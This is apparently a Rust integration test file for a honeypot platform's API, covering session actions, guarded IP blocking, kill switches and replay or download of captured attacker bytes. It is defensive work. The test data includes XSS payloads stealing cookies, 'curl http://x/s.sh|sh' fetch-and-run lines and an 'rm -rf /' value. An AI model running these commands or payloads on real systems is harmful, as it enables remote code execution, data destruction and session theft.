//! Session actions (each with its own permission; blocking within guard rails; control of
//! running sessions; twin hand-over under the decoy's policy) and session replay (attacker
//! bytes only as base64 data, audited). Every call goes through the application and is checked
//! against the published contract.

use super::common;
#[path = "../fixtures/mod-ops/support.rs"]
mod support;

use std::sync::Arc;

use base64::Engine;
use bytes::Bytes;
use http::{Method, StatusCode};
use proptest::prelude::*;
use proptest::test_runner::{Config, TestRunner};
use rsh_api::etag::RecordMeta;
use rsh_api::modules::artifacts::model::{ArtifactCatalog, MemoryArtifactCatalog, StoredArtifact};
use rsh_api::modules::detection::routing::KnownScanner;
use rsh_api::modules::sessions::actions::{
    AllowList, BlockingFeed, LabReplayQueue, MemoryAllowList, MemoryBlockingFeed,
    MemoryLabReplayQueue, MemorySessionControl, SessionControl,
};
use rsh_api::modules::sessions::model::{MemorySessionStore, record_from_events};
use rsh_api::modules::sessions::objects::{
    DOWNLOAD_CSP, ObjectCatalog, ObjectKind, SessionObjectCatalog,
};
use rsh_api::modules::sessions::replay::{
    FrameDirection, FrameOrigin, MemoryReplaySource, ReplayKind, ReplaySource, SourceFrame,
};
use rsh_api::modules::shared::{Stored, memory_repo};
use rsh_api::store::Repository;
use rsh_core::event::{Dataset, Event};
use rsh_core::fleet::Decoy;
use rsh_core::ports::ObjectStore;
use rsh_core::vocab::AttackStage;
use rsh_core::{PersonaId, SessionId, Sha256Digest, Timestamp, TransactionId};
use serde_json::{Value, json};
use support::{Spec, World, decoy};

/// A public address outside every protected range and allow-list of these tests.
const PUBLIC: &str = "185.220.101.5";

struct T {
    w: World,
    feed: Arc<MemoryBlockingFeed>,
    allow: Arc<MemoryAllowList>,
    lab: Arc<MemoryLabReplayQueue>,
    control: Arc<MemorySessionControl>,
    decoys: Arc<dyn Repository<Stored<Decoy>>>,
    replay: Arc<MemoryReplaySource>,
}

async fn setup() -> T {
    let feed = Arc::new(MemoryBlockingFeed::default());
    let scanners = memory_repo::<KnownScanner>(100);
    // The sharing module's allow-list, which the session guard reads too.
    let shared_allow: Arc<dyn Repository<rsh_api::modules::sharing::model::AllowEntry>> =
        Arc::new(rsh_api::store::MemoryRepository::new(1000));
    let allow = Arc::new(MemoryAllowList::with_shared(
        scanners.clone(),
        shared_allow.clone(),
    ));
    let lab = Arc::new(MemoryLabReplayQueue::default());
    let control = Arc::new(MemorySessionControl::default());
    let decoys = memory_repo::<Decoy>(100);
    let objects: Arc<dyn ObjectStore> = Arc::new(rsh_core::ports::memory::MemoryObjectStore::new(
        rsh_core::ports::memory::ObjectStoreLimits::default(),
    ));
    let replay = Arc::new(MemoryReplaySource::new(objects));
    let (f, a, l, c, d, r) = (
        feed.clone(),
        allow.clone(),
        lab.clone(),
        control.clone(),
        decoys.clone(),
        replay.clone(),
    );
    let w = World::new(move |b| {
        b.with_port::<dyn BlockingFeed>(f)
            .with_port::<dyn Repository<Stored<KnownScanner>>>(scanners)
            .with_port::<dyn AllowList>(a)
            .with_port::<dyn Repository<rsh_api::modules::sharing::model::AllowEntry>>(shared_allow)
            .with_port::<dyn LabReplayQueue>(l)
            .with_port::<dyn SessionControl>(c)
            .with_port::<dyn Repository<Stored<Decoy>>>(d)
            .with_port::<dyn ReplaySource>(r)
    })
    .await;
    T {
        w,
        feed,
        allow,
        lab,
        control,
        decoys,
        replay,
    }
}

async fn add_decoy(t: &T, addresses: &[&str], twin: bool) {
    let persona = PersonaId::generate(&rsh_base::TestEnv::new(common::START, 99));
    let d: Decoy = serde_json::from_value(json!({
        "id": decoy(), "name": "edge vpn", "persona": persona,
        "profiles": [{"profile": "example-edge@1.0.0", "surfaces": [{"port": 443, "protocol": "https"}]}],
        "addresses": addresses, "sensor_group": "eu", "exposure": "internal", "lifecycle": "draft",
        "twin_policy": {"enabled": twin, "pool": "edge-twins", "max_concurrent": 2, "max_session_seconds": 900}
    }))
    .expect("decoy shape");
    let now = Timestamp::from_unix_seconds(common::START as i64).unwrap();
    let stored = Stored {
        spec: d,
        meta: RecordMeta::new(now, "user:fixture"),
    };
    match t.decoys.get(&decoy()).await.unwrap() {
        Some(v) => {
            t.decoys.update(&decoy(), v.revision, stored).await.unwrap();
        }
        None => {
            t.decoys.insert(&decoy(), stored).await.unwrap();
        }
    }
}

fn act(id: SessionId, action: &str) -> String {
    format!("/api/v1/sessions/{id}/actions/{action}")
}

/// What the farm says of a request it kept whole.
fn whole_request_kept() -> Value {
    json!({"request_sha256": "ab".repeat(32), "request_form": "exact",
           "request_truncated": false})
}

/// The lab is given the whole request as the client sent it, or nothing: never the body alone,
/// a cut request or a rebuilt one.
#[tokio::test]
async fn a_replay_takes_only_a_whole_exact_request() {
    let t = setup().await;
    let w = &t.w;
    let c = w.h.contract();
    let dec = w.h.token("dec", &["deception"]);
    let whole = "ab".repeat(32);
    let body = "cd".repeat(32);
    let with = |capture: Value| {
        w.session_with(Spec::http(PUBLIC, "/login"), |doc| {
            doc["rshoney"]["capture"] = capture
        })
    };
    let mut truncated = whole_request_kept();
    truncated["request_truncated"] = json!(true);
    let mut rebuilt = whole_request_kept();
    rebuilt["request_form"] = json!("rebuilt");
    for (capture, why) in [
        (
            json!({"request_body_sha256": body}),
            "no complete request was kept",
        ),
        (
            json!({"request_body_sha256": body, "request_not_kept": "budget"}),
            "no room",
        ),
        (truncated, "truncated"),
        (rebuilt, "rebuilt"),
    ] {
        let sid = with(capture);
        let r = w.h.post(&act(sid, "replay_in_lab"), &dec, json!({})).await;
        assert_eq!(r.code(), "conflict", "{why}: {}", r.text());
        c.check("runSessionAction", &r);
        assert!(
            r.json["detail"].as_str().unwrap().contains(why),
            "{}",
            r.text()
        );
    }
    assert!(t.lab.queued.lock().is_empty());

    let mut capture = whole_request_kept();
    capture["request_body_sha256"] = json!(body);
    let sid = with(capture);
    let r = w.h.post(&act(sid, "replay_in_lab"), &dec, json!({})).await;
    assert_eq!(r.status, StatusCode::ACCEPTED, "{}", r.text());
    c.check("runSessionAction", &r);
    assert!(r.json.get("refused").is_none(), "{}", r.text());
    let queued = t.lab.queued.lock();
    assert_eq!(
        queued[0].requests[0].request_sha256.map(|s| s.to_hex()),
        Some(whole)
    );
}

#[tokio::test]
async fn each_action_needs_its_own_permission() {
    let t = setup().await;
    let w = &t.w;
    let c = w.h.contract();
    add_decoy(&t, &["10.20.0.5"], true).await;
    let tok = |sub: &str, role: &str| w.h.token(sub, &[role]);
    let (viewer, analyst, detection, deception, intel, auditor) = (
        tok("vic", "viewer"),
        tok("ana", "analyst"),
        tok("dee", "detection"),
        tok("dec", "deception"),
        tok("ivy", "intel"),
        tok("aud", "auditor"),
    );
    let reason = json!({"reason": "exploit of a known flaw"});
    // (action, body, allowed, refused)
    let table: Vec<(&str, Value, &String, &String)> = vec![
        ("replay_in_lab", json!({}), &deception, &viewer),
        ("replay_in_lab", json!({}), &analyst, &auditor),
        (
            "draft_rule",
            json!({"format": "suricata"}),
            &detection,
            &analyst,
        ),
        (
            "open_case",
            json!({"title": "VPN exploit"}),
            &analyst,
            &deception,
        ),
        ("block_source", reason.clone(), &intel, &detection),
        ("watch", json!({"note": "follow up"}), &viewer, &viewer),
        ("end_session", reason.clone(), &analyst, &detection),
        ("hand_over_to_twin", reason.clone(), &deception, &analyst),
    ];
    for (action, body, allowed, refused) in table {
        let sid = w.session_with(
            Spec::http(PUBLIC, "/remote/logincheck").stage(AttackStage::Trigger),
            |doc| doc["rshoney"]["capture"] = whole_request_kept(),
        );
        if !std::ptr::eq(allowed, refused) {
            let r = w.h.post(&act(sid, action), refused, body.clone()).await;
            assert_eq!(r.status, StatusCode::FORBIDDEN, "{action}: {}", r.text());
            assert_eq!(r.code(), "forbidden");
            c.check("runSessionAction", &r);
        }
        let r = w.h.post(&act(sid, action), allowed, body).await;
        assert_eq!(r.status, StatusCode::ACCEPTED, "{action}: {}", r.text());
        c.check("runSessionAction", &r);
        assert_eq!(r.json["action"], action);
        assert_eq!(r.json["session"], sid.to_string());
        if action == "open_case" {
            // The case is in the cases module, with the session attached.
            let case = r.json["case_id"].as_str().unwrap().to_owned();
            let got = w.h.get(&format!("/api/v1/cases/{case}"), allowed).await;
            assert_eq!(got.status, StatusCode::OK, "{}", got.text());
            assert_eq!(got.json["title"], "VPN exploit");
            assert_eq!(got.json["status"], "open");
            assert_eq!(got.json["items"][0]["kind"], "session");
            assert_eq!(got.json["items"][0]["ref_id"], sid.to_string());
        }
        let audited = w.audited(&format!("sessions.action.{action}"));
        assert!(
            audited.iter().any(|a| a["object"]["id"] == sid.to_string()),
            "{action} not audited"
        );
    }
    // Without a token: 401 for every action.
    let sid = w.session(Spec::http(PUBLIC, "/x"));
    let r =
        w.h.call(Method::POST, &act(sid, "watch"), None, Some(json!({})))
            .await;
    assert_eq!(r.status, StatusCode::UNAUTHORIZED);
    c.check("runSessionAction", &r);
    // Effects went through their ports.
    assert_eq!(t.lab.queued.lock().len(), 2);
    assert_eq!(t.feed.entries.lock().len(), 1);
    assert_eq!(t.control.sent.lock().len(), 2);
    // Refusals were audited as denied.
    let denied = w
        .audit()
        .into_iter()
        .filter(|r| r["outcome"] == "denied")
        .count();
    assert!(denied >= 7, "{denied}");
    // The draft and the pin exist where their modules serve them.
    let r = w.h.get("/api/v1/detection/drafts", &viewer).await;
    assert_eq!(r.json["items"].as_array().unwrap().len(), 1);
    assert_eq!(r.json["items"][0]["format"], "suricata");
    let r = w.h.get("/api/v1/live/pins", &viewer).await;
    assert_eq!(r.json["items"].as_array().unwrap().len(), 1, "{}", r.text());
    let r = w.h.get("/api/v1/live/pins", &analyst).await;
    assert_eq!(
        r.json["items"].as_array().unwrap().len(),
        0,
        "pins are personal"
    );
}

#[tokio::test]
async fn blocking_never_touches_protected_own_or_allow_listed_addresses() {
    let t = setup().await;
    let w = &t.w;
    let c = w.h.contract();
    let ana = w.h.token("ana", &["analyst"]);
    let det = w.h.token("dee", &["detection"]);
    add_decoy(&t, &["45.79.1.1"], false).await;
    let reason = json!({"reason": "exploit of a known flaw"});
    let block = |ip: &str| {
        let sid = w.session(Spec::http(ip, "/remote/logincheck").stage(AttackStage::Execution));
        act(sid, "block_source")
    };

    // Protected ranges, whatever the evidence.
    for ip in [
        "10.1.2.3",
        "192.168.1.1",
        "127.0.0.1",
        "203.0.113.7",
        "100.64.0.1",
        "::1",
        "fd00::1",
        "2001:db8::1",
        "::ffff:10.0.0.1",
        "224.0.0.1",
    ] {
        let r = w.h.post(&block(ip), &ana, reason.clone()).await;
        assert_eq!(r.code(), "policy_violation", "{ip}: {}", r.text());
        assert!(
            r.json["detail"].as_str().unwrap().starts_with("protected"),
            "{ip}: {}",
            r.text()
        );
        c.check("runSessionAction", &r);
    }
    // The platform's own decoy address.
    let r = w.h.post(&block("45.79.1.1"), &ana, reason.clone()).await;
    assert!(
        r.json["detail"]
            .as_str()
            .unwrap_or("")
            .starts_with("protected"),
        "{}",
        r.text()
    );
    // A known scanner (added through the detection module) and an operator allow-list entry.
    let r = w
        .h
        .post(
            "/api/v1/detection/known-scanners",
            &det,
            json!({"name": "Research scanner", "networks": ["45.33.32.0/24"], "reason": "published ranges"}),
        )
        .await;
    assert_eq!(r.status, StatusCode::CREATED, "{}", r.text());
    let r = w.h.post(&block("45.33.32.156"), &ana, reason.clone()).await;
    assert!(
        r.json["detail"]
            .as_str()
            .unwrap_or("")
            .starts_with("allow_listed"),
        "{}",
        r.text()
    );
    c.check("runSessionAction", &r);
    assert!(t.allow.allow("198.18.0.0/15", "alw_cdn", "benchmark"));
    assert!(
        t.allow
            .allow("91.198.174.0/24", "alw_partner", "partner egress")
    );
    let r =
        w.h.post(&block("91.198.174.10"), &ana, reason.clone())
            .await;
    assert!(
        r.json["detail"]
            .as_str()
            .unwrap_or("")
            .starts_with("allow_listed"),
        "{}",
        r.text()
    );
    // An entry of the sharing allow-list (the one the publication guard rails read).
    let int = w.h.token("int", &["intel"]);
    let r = w
        .h
        .post(
            "/api/v1/allow-list",
            &int,
            json!({"category": "shared_egress", "kind": "network", "value": "100.24.0.0/16", "note": "cloud NAT"}),
        )
        .await;
    assert_eq!(r.status, StatusCode::CREATED, "{}", r.text());
    let entry = r.json["id"].as_str().unwrap().to_owned();
    let r = w.h.post(&block("100.24.8.9"), &ana, reason.clone()).await;
    assert_eq!(r.code(), "policy_violation", "{}", r.text());
    let detail = r.json["detail"].as_str().unwrap_or("");
    assert!(detail.starts_with("allow_listed"), "{}", r.text());
    assert!(detail.contains(&entry), "the entry is named: {}", r.text());
    // Nothing reached the feed.
    assert!(t.feed.entries.lock().is_empty());
    assert!(w.audited("sessions.action.block_source").is_empty());

    // Evidence: a scanner's check is not enough.
    let sid = w.session(Spec::http(PUBLIC, "/").stage(AttackStage::Check));
    let r =
        w.h.post(&act(sid, "block_source"), &ana, reason.clone())
            .await;
    assert!(
        r.json["detail"]
            .as_str()
            .unwrap_or("")
            .starts_with("insufficient_evidence"),
        "{}",
        r.text()
    );
    // A reason is required; the lifetime is bounded; options of other actions are refused.
    let url = block(PUBLIC);
    for bad in [
        json!({}),
        json!({"reason": "x", "ttl_seconds": 91 * 86_400}),
        json!({"reason": "x", "ttl_seconds": 0}),
        json!({"reason": "x", "note": "n"}),
    ] {
        let r = w.h.post(&url, &ana, bad.clone()).await;
        assert_eq!(
            r.status,
            StatusCode::UNPROCESSABLE_ENTITY,
            "{bad}: {}",
            r.text()
        );
        c.check("runSessionAction", &r);
    }
    // Accepted: one address, expiring, merged on repeat.
    let r =
        w.h.post(
            &url,
            &ana,
            json!({"reason": "exploit", "ttl_seconds": 3600}),
        )
        .await;
    assert_eq!(r.status, StatusCode::ACCEPTED, "{}", r.text());
    c.check("runSessionAction", &r);
    assert_eq!(r.json["feed_entry"]["address"], PUBLIC);
    assert_eq!(r.json["feed_entry"]["expires_at"], "2026-01-01T01:00:00Z");
    let r = w.h.post(&block(PUBLIC), &ana, reason).await;
    assert_eq!(r.status, StatusCode::ACCEPTED);
    let entries = t.feed.entries.lock().clone();
    assert_eq!(entries.len(), 1);
    assert_eq!(entries[0].sessions.len(), 2);
    assert_eq!(w.audited("sessions.action.block_source").len(), 2);
}

#[tokio::test]
async fn ending_and_handing_over_follow_the_session_and_the_twin_policy() {
    let t = setup().await;
    let w = &t.w;
    let c = w.h.contract();
    let ana = w.h.token("ana", &["analyst"]);
    let dec = w.h.token("dec", &["deception"]);
    let reason = json!({"reason": "contain"});

    let sid = w.session(Spec::http(PUBLIC, "/x"));
    let r = w.h.post(&act(sid, "end_session"), &ana, json!({})).await;
    assert_eq!(
        r.status,
        StatusCode::UNPROCESSABLE_ENTITY,
        "reason required"
    );
    c.check("runSessionAction", &r);
    let r =
        w.h.post(&act(sid, "end_session"), &ana, reason.clone())
            .await;
    assert_eq!(r.status, StatusCode::ACCEPTED, "{}", r.text());
    assert_eq!(r.json["status"], "queued");
    // What ends it: a session switch in the signed list, which sensors and farm nodes apply.
    let switch = r.json["command"].as_str().unwrap().to_owned();
    let got =
        w.h.get(&format!("/api/v1/kill-switches/{switch}"), &ana)
            .await;
    assert_eq!(got.status, StatusCode::OK, "{}", got.text());
    assert_eq!(got.json["scope"], "session");
    assert_eq!(got.json["target"], sid.to_string());
    assert_eq!(got.json["state"], "engaged");
    let published =
        w.h.app
            .port::<dyn Repository<rsh_api::modules::fleet::model::Published>>()
            .unwrap()
            .get(rsh_api::modules::fleet::state::KILL_KEY)
            .await
            .unwrap()
            .expect("no kill list published");
    let list = &published.value.documents["all"].payload;
    assert!(list.contains(&sid.to_string()), "{list}");
    let r =
        w.h.post(&act(sid, "end_session"), &ana, reason.clone())
            .await;
    assert_eq!(r.code(), "conflict");
    c.check("runSessionAction", &r);

    // Hand-over: unknown decoy, then a decoy whose twin policy is off, then on.
    let sid = w.session(Spec::http(PUBLIC, "/x"));
    let r =
        w.h.post(&act(sid, "hand_over_to_twin"), &dec, reason.clone())
            .await;
    assert_eq!(r.code(), "policy_violation", "{}", r.text());
    c.check("runSessionAction", &r);
    add_decoy(&t, &["10.20.0.5"], false).await;
    let r =
        w.h.post(&act(sid, "hand_over_to_twin"), &dec, reason.clone())
            .await;
    assert!(
        r.json["detail"]
            .as_str()
            .unwrap_or("")
            .starts_with("twin_policy"),
        "{}",
        r.text()
    );
    add_decoy(&t, &["10.20.0.5"], true).await;
    let r =
        w.h.post(&act(sid, "hand_over_to_twin"), &dec, reason.clone())
            .await;
    assert_eq!(r.status, StatusCode::ACCEPTED, "{}", r.text());
    c.check("runSessionAction", &r);
    let sent = t.control.sent.lock().clone();
    let (verb, cmd) = sent.last().unwrap();
    assert_eq!(verb, "hand_over");
    assert_eq!(cmd.twin_pool.as_deref(), Some("edge-twins"));
    assert_eq!(cmd.max_session_seconds, Some(900));

    // Unknown sessions, unknown actions, unknown options.
    let ghost = SessionId::generate(&rsh_base::TestEnv::new(1, 1));
    let r = w.h.post(&act(ghost, "watch"), &ana, json!({})).await;
    assert_eq!(r.status, StatusCode::NOT_FOUND);
    c.check("runSessionAction", &r);
    let r = w.h.post(&act(sid, "explode"), &ana, json!({})).await;
    assert_eq!(r.code(), "invalid_parameter");
    c.check("runSessionAction", &r);
    let r =
        w.h.post(&act(sid, "watch"), &ana, json!({"shell": "rm -rf /"}))
            .await;
    assert_eq!(r.status.as_u16() / 100, 4);
    c.check("runSessionAction", &r);
    // Lab replay checks the transactions named.
    let other = TransactionIdOf::new();
    let r =
        w.h.post(
            &act(sid, "replay_in_lab"),
            &ana,
            json!({"transactions": [other.0]}),
        )
        .await;
    assert_eq!(r.status, StatusCode::UNPROCESSABLE_ENTITY, "{}", r.text());
    c.check("runSessionAction", &r);
}

struct TransactionIdOf(String);

impl TransactionIdOf {
    fn new() -> Self {
        Self(rsh_core::TransactionId::generate(&rsh_base::TestEnv::new(5, 5)).to_string())
    }
}

fn decode(frame: &Value) -> Vec<u8> {
    base64::engine::general_purpose::STANDARD
        .decode(frame["data_b64"].as_str().unwrap())
        .unwrap()
}

#[tokio::test]
async fn replay_serves_attacker_bytes_only_as_data() {
    let t = setup().await;
    let w = &t.w;
    let c = w.h.contract();
    let viewer = w.h.token("vic", &["viewer"]);
    let xss = "/<script>alert(document.cookie)</script><img src=x onerror=alert(1)>";
    let sid = w.session(Spec::http(PUBLIC, xss));
    let r =
        w.h.get(&format!("/api/v1/sessions/{sid}/replay"), &viewer)
            .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text());
    c.check("getSessionReplay", &r);
    let h = |n: &str| {
        r.headers
            .get(n)
            .and_then(|v| v.to_str().ok())
            .unwrap_or("")
            .to_owned()
    };
    assert_eq!(h("content-type"), "application/json");
    assert_eq!(h("x-content-type-options"), "nosniff");
    assert_eq!(h("cache-control"), "no-store");
    assert!(h("content-disposition").starts_with("attachment"));
    assert!(
        !r.text().contains("<script"),
        "attacker markup served as text: {}",
        r.text()
    );
    assert!(!r.text().contains("onerror"));
    let f = &r.json["frames"][0];
    assert_eq!(f["media_type"], "application/octet-stream");
    assert_eq!(f["kind"], "http");
    assert_eq!(f["origin"], "event");
    assert_eq!(decode(f), format!("GET {xss}").into_bytes());
    // An audited sensitive read.
    let a = w.audited("getSessionReplay");
    assert_eq!(a.len(), 1);
    assert_eq!(a[0]["object"]["id"], sid.to_string());

    // Terminal stream.
    let ssh = w.session(Spec::ssh(PUBLIC, "uname -a; curl http://x/s.sh|sh"));
    let r =
        w.h.get(
            &format!("/api/v1/sessions/{ssh}/replay?kind=terminal"),
            &viewer,
        )
        .await;
    c.check("getSessionReplay", &r);
    assert_eq!(r.json["frames"].as_array().unwrap().len(), 1);
    assert_eq!(
        decode(&r.json["frames"][0]),
        b"uname -a; curl http://x/s.sh|sh"
    );
    let r =
        w.h.get(&format!("/api/v1/sessions/{ssh}/replay?kind=http"), &viewer)
            .await;
    assert!(r.json["frames"].as_array().unwrap().is_empty());

    // Recorded frames: cut at 64 KiB, paged.
    let rec = w.session(Spec::http(PUBLIC, "/rec"));
    let at = Timestamp::from_unix_seconds(common::START as i64 + 2).unwrap();
    let big = Bytes::from(vec![b'<'; 100_000]);
    let frames: Vec<SourceFrame> = (0..5)
        .map(|i| SourceFrame {
            at,
            kind: ReplayKind::Terminal,
            direction: if i % 2 == 0 {
                FrameDirection::ClientToServer
            } else {
                FrameDirection::ServerToClient
            },
            transaction: None,
            origin: FrameOrigin::Recorded,
            bytes: if i == 0 {
                big.clone()
            } else {
                Bytes::from(format!("\x1b]0;frame {i}\x07\r\n"))
            },
        })
        .collect();
    assert!(t.replay.record(rec, frames));
    let r =
        w.h.get(&format!("/api/v1/sessions/{rec}/replay?limit=2"), &viewer)
            .await;
    c.check("getSessionReplay", &r);
    let fr = r.json["frames"].as_array().unwrap();
    assert_eq!(fr.len(), 2);
    assert_eq!(fr[0]["truncated"], true);
    assert_eq!(fr[0]["length"], 100_000);
    assert_eq!(decode(&fr[0]).len(), 64 * 1024);
    assert_eq!(fr[0]["offset_ms"], 2000);
    assert_eq!(r.json["next_from"], 2);
    let r =
        w.h.get(
            &format!("/api/v1/sessions/{rec}/replay?limit=2&from=4"),
            &viewer,
        )
        .await;
    assert_eq!(r.json["frames"].as_array().unwrap().len(), 1);
    assert!(r.json.get("next_from").is_none());
    assert_eq!(decode(&r.json["frames"][0]), b"\x1b]0;frame 4\x07\r\n");

    // Parameters and access.
    for q in ["limit=0", "limit=501", "kind=video", "from=-1", "raw=1"] {
        let r =
            w.h.get(&format!("/api/v1/sessions/{sid}/replay?{q}"), &viewer)
                .await;
        assert_eq!(r.code(), "invalid_parameter", "{q}: {}", r.text());
        c.check("getSessionReplay", &r);
    }
    let ghost = SessionId::generate(&rsh_base::TestEnv::new(1, 1));
    let r =
        w.h.get(&format!("/api/v1/sessions/{ghost}/replay"), &viewer)
            .await;
    assert_eq!(r.status, StatusCode::NOT_FOUND);
    c.check("getSessionReplay", &r);
    let r =
        w.h.call(
            Method::GET,
            &format!("/api/v1/sessions/{sid}/replay"),
            None,
            None,
        )
        .await;
    assert_eq!(r.status, StatusCode::UNAUTHORIZED);
}

/// The sealed manifest of a session with nothing marked.
pub(crate) async fn sealed_manifest(sid: SessionId) -> Bytes {
    use rsh_recorder::{ManifestSigner, MemorySink, NullObserver, Recorder, RecorderConfig};
    let recorder = Recorder::new(
        RecorderConfig::default(),
        Arc::new(MemorySink::new()),
        Arc::new(NullObserver),
        Arc::new(rsh_base::TestEnv::new(common::START, 8)),
        ManifestSigner::from_seed([7; 32], "test"),
    );
    let mut conn = rsh_base::ConnInfo::for_test();
    conn.session_id = sid.to_string();
    let session = recorder.start_session(conn);
    session.finish().await.unwrap().manifest_json
}

#[tokio::test]
async fn downloads_never_hand_a_browser_something_to_run() {
    let t = setup().await;
    let w = &t.w;
    let c = w.h.contract();
    let ann = w.h.token("ann", &["analyst"]);
    let vic = w.h.token("vic", &["viewer"]);
    let aud = w.h.token("aud", &["auditor"]);
    let put = |b: &'static [u8]| {
        let objects = w.objects.clone();
        async move { objects.put(Bytes::from_static(b)).await.unwrap().sha256 }
    };
    let get = |sha: Sha256Digest, token: String| async move {
        w.h.get(&format!("/api/v1/objects/{}", sha.to_hex()), &token)
            .await
    };

    // A session whose capture is a recording (its sealed manifest, as the recorder writes
    // it: a manifest that cannot be read is treated as marked) and whose bodies are captured
    // content.
    let env = rsh_base::TestEnv::new(common::START, 31);
    let sid = SessionId::generate(&env);
    let recording = sealed_manifest(sid).await;
    let pcap = w.objects.put(recording.clone()).await.unwrap().sha256;
    let request = put(b"POST /x HTTP/1.1\r\n\r\n<html><script>alert(1)</script>").await;
    let response = put(b"plain text that looks harmless").await;
    let mut e = Event::new(
        Timestamp::from_unix_seconds(common::START as i64).unwrap(),
        Dataset::Http,
    );
    let mut conn = rsh_base::ConnInfo::for_test();
    conn.session_id = sid.to_string();
    e.set_conn(&conn);
    let mut rec = record_from_events(sid, vec![(TransactionId::generate(&env), e)]).unwrap();
    rec.summary.capture_sha256 = Some(pcap);
    rec.transactions[0].request_sha256 = Some(request);
    rec.transactions[0].response_sha256 = Some(response);
    w.store.insert(rec).unwrap();

    // The session page links the recording to downloadObject and the bodies to the replay.
    let r = w.h.get(&format!("/api/v1/sessions/{sid}"), &vic).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text());
    c.check("getSession", &r);
    let links = r.json["links"].as_array().unwrap();
    let href = |kind: &str| {
        links
            .iter()
            .find(|l| l["kind"] == kind)
            .and_then(|l| l["href"].as_str())
            .unwrap()
            .to_owned()
    };
    assert_eq!(
        href("capture"),
        format!("/api/v1/objects/{}", pcap.to_hex())
    );
    for kind in ["request", "response"] {
        assert_eq!(
            href(kind),
            format!("/api/v1/sessions/{sid}/replay?kind=http")
        );
    }

    // The recording: served as an opaque attachment, audited.
    let r = get(pcap, ann.clone()).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.text());
    c.check("downloadObject", &r);
    assert_eq!(r.bytes, recording);
    let hd = |n: &str| {
        r.headers
            .get(n)
            .and_then(|v| v.to_str().ok())
            .unwrap_or("")
            .to_owned()
    };
    assert_eq!(hd("content-type"), "application/octet-stream");
    assert_eq!(
        hd("content-disposition"),
        format!("attachment; filename=\"{}.bin\"", pcap.to_hex())
    );
    assert_eq!(hd("x-content-type-options"), "nosniff");
    // Nothing loads or runs: the handler's policy (with `sandbox`) survives the edge layer.
    let csp = hd("content-security-policy");
    assert_eq!(csp, DOWNLOAD_CSP);
    assert!(csp.contains("sandbox"), "{csp}");
    assert!(DOWNLOAD_CSP.starts_with("default-src 'none'"));
    assert_eq!(hd("cache-control"), "no-store");
    assert!(hd("digest").starts_with("sha-256="));
    let ok = w.audited("downloadObject");
    assert_eq!(ok.len(), 1);
    assert_eq!(ok[0]["object"]["id"], pcap.to_hex());
    assert_eq!(ok[0]["detail"]["kind"], "recording");

    // Roles without evidence.download are refused, and the refusal is audited.
    for token in [&vic, &aud] {
        let r = get(pcap, token.clone()).await;
        assert_eq!(r.status, StatusCode::FORBIDDEN);
        c.check("downloadObject", &r);
    }
    assert_eq!(w.denied("downloadObject").len(), 2);

    // Captured content is never served raw, whatever it looks like.
    for sha in [request, response] {
        let r = get(sha, ann.clone()).await;
        assert_eq!(r.code(), "policy_violation", "{}", r.text());
        c.check("downloadObject", &r);
        assert!(r.text().contains("replay"), "{}", r.text());
        assert!(!r.text().contains("<script"));
    }

    // Unknown origin: refused when a browser or an OS could run or render it.
    for bytes in [
        &b"MZ\x90\x00\x03\x00\x00\x00"[..],
        b"\x7fELF\x02\x01\x01",
        b"#!/bin/sh\ncurl http://x/s|sh",
        b"<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\"/>",
        b"  <!DOCTYPE html><title>x</title>",
        b"%PDF-1.7\n",
        b"\x00asm\x01\x00\x00\x00",
    ] {
        let sha = w
            .objects
            .put(Bytes::copy_from_slice(bytes))
            .await
            .unwrap()
            .sha256;
        let r = get(sha, ann.clone()).await;
        assert_eq!(r.code(), "policy_violation", "{bytes:?}: {}", r.text());
        c.check("downloadObject", &r);
    }
    // An encrypted package (what the artifacts module builds) is served.
    let zip = put(b"PK\x03\x04\x14\x00\x01\x00encrypted").await;
    common::built(&w.h, zip).await;
    assert_eq!(get(zip, ann.clone()).await.status, StatusCode::OK);
    // Every refusal is recorded as a failed sensitive read; no refused byte left.
    let failed: Vec<Value> = w
        .audit()
        .into_iter()
        .filter(|r| r["action"] == "downloadObject" && r["outcome"] == "failed")
        .collect();
    assert_eq!(failed.len(), 2 + 7);
    assert!(
        failed.iter().all(|r| r["error"] == "policy_violation"),
        "{failed:?}"
    );
    assert_eq!(w.audited("downloadObject").len(), 2);
}

#[tokio::test]
async fn catalogued_captures_and_samples_are_refused_even_when_they_look_inert() {
    let catalog = Arc::new(SessionObjectCatalog::new(Arc::new(
        MemorySessionStore::default(),
    )));
    let artifacts = Arc::new(MemoryArtifactCatalog::new(10));
    let (c2, a2) = (catalog.clone(), artifacts.clone());
    let w = World::new(move |b| {
        b.with_port::<dyn ObjectCatalog>(c2)
            .with_port::<dyn ArtifactCatalog>(a2)
    })
    .await;
    let c = w.h.contract();
    let ann = w.h.token("ann", &["analyst"]);
    let put = |b: &'static [u8]| {
        let objects = w.objects.clone();
        async move { objects.put(Bytes::from_static(b)).await.unwrap().sha256 }
    };
    let (h, ann) = (&w.h, &ann);
    let get = |sha: Sha256Digest| async move {
        h.get(&format!("/api/v1/objects/{}", sha.to_hex()), ann)
            .await
    };

    // An object nobody can say anything about is given only to who reads clear passwords.
    let jar = put(b"PK\x03\x04META-INF/MANIFEST.MF").await;
    assert_eq!(get(jar).await.code(), "forbidden");
    // A file the platform built is served...
    common::built(h, jar).await;
    assert_eq!(get(jar).await.status, StatusCode::OK);
    // ... and refused once the catalog knows an attacker sent it.
    assert!(catalog.register(jar, ObjectKind::CapturedContent));
    let r = get(jar).await;
    assert_eq!(r.code(), "policy_violation", "{}", r.text());
    c.check("downloadObject", &r);

    // A sample the artifacts module catalogues is captured content by definition.
    let sample = put(b"PK\x03\x04classes.dex dropper").await;
    assert_eq!(catalog.kind(&sample).await.unwrap(), None);
    let stored: StoredArtifact = serde_json::from_value(json!({
        "sha256": sample.to_hex(),
        "sha1": "0".repeat(40),
        "md5": "0".repeat(32),
        "size": 30,
        "tlsh": null,
        "file_type": "zip",
        "mime": null,
        "names": ["update.apk"],
        "family": null,
        "family_confidence": null,
        "capabilities": [],
        "detonation": "not_submitted",
        "verdict": null,
        "first_seen": "2026-01-01T00:00:00Z",
        "last_seen": "2026-01-01T00:00:00Z",
        "sightings": 1,
        "decoys": [],
        "source_ips": [],
        "channels": [],
        "tags": [],
        "sample_held": true
    }))
    .unwrap();
    artifacts.upsert(stored).await.unwrap();
    let r = get(sample).await;
    assert_eq!(r.code(), "policy_violation", "{}", r.text());
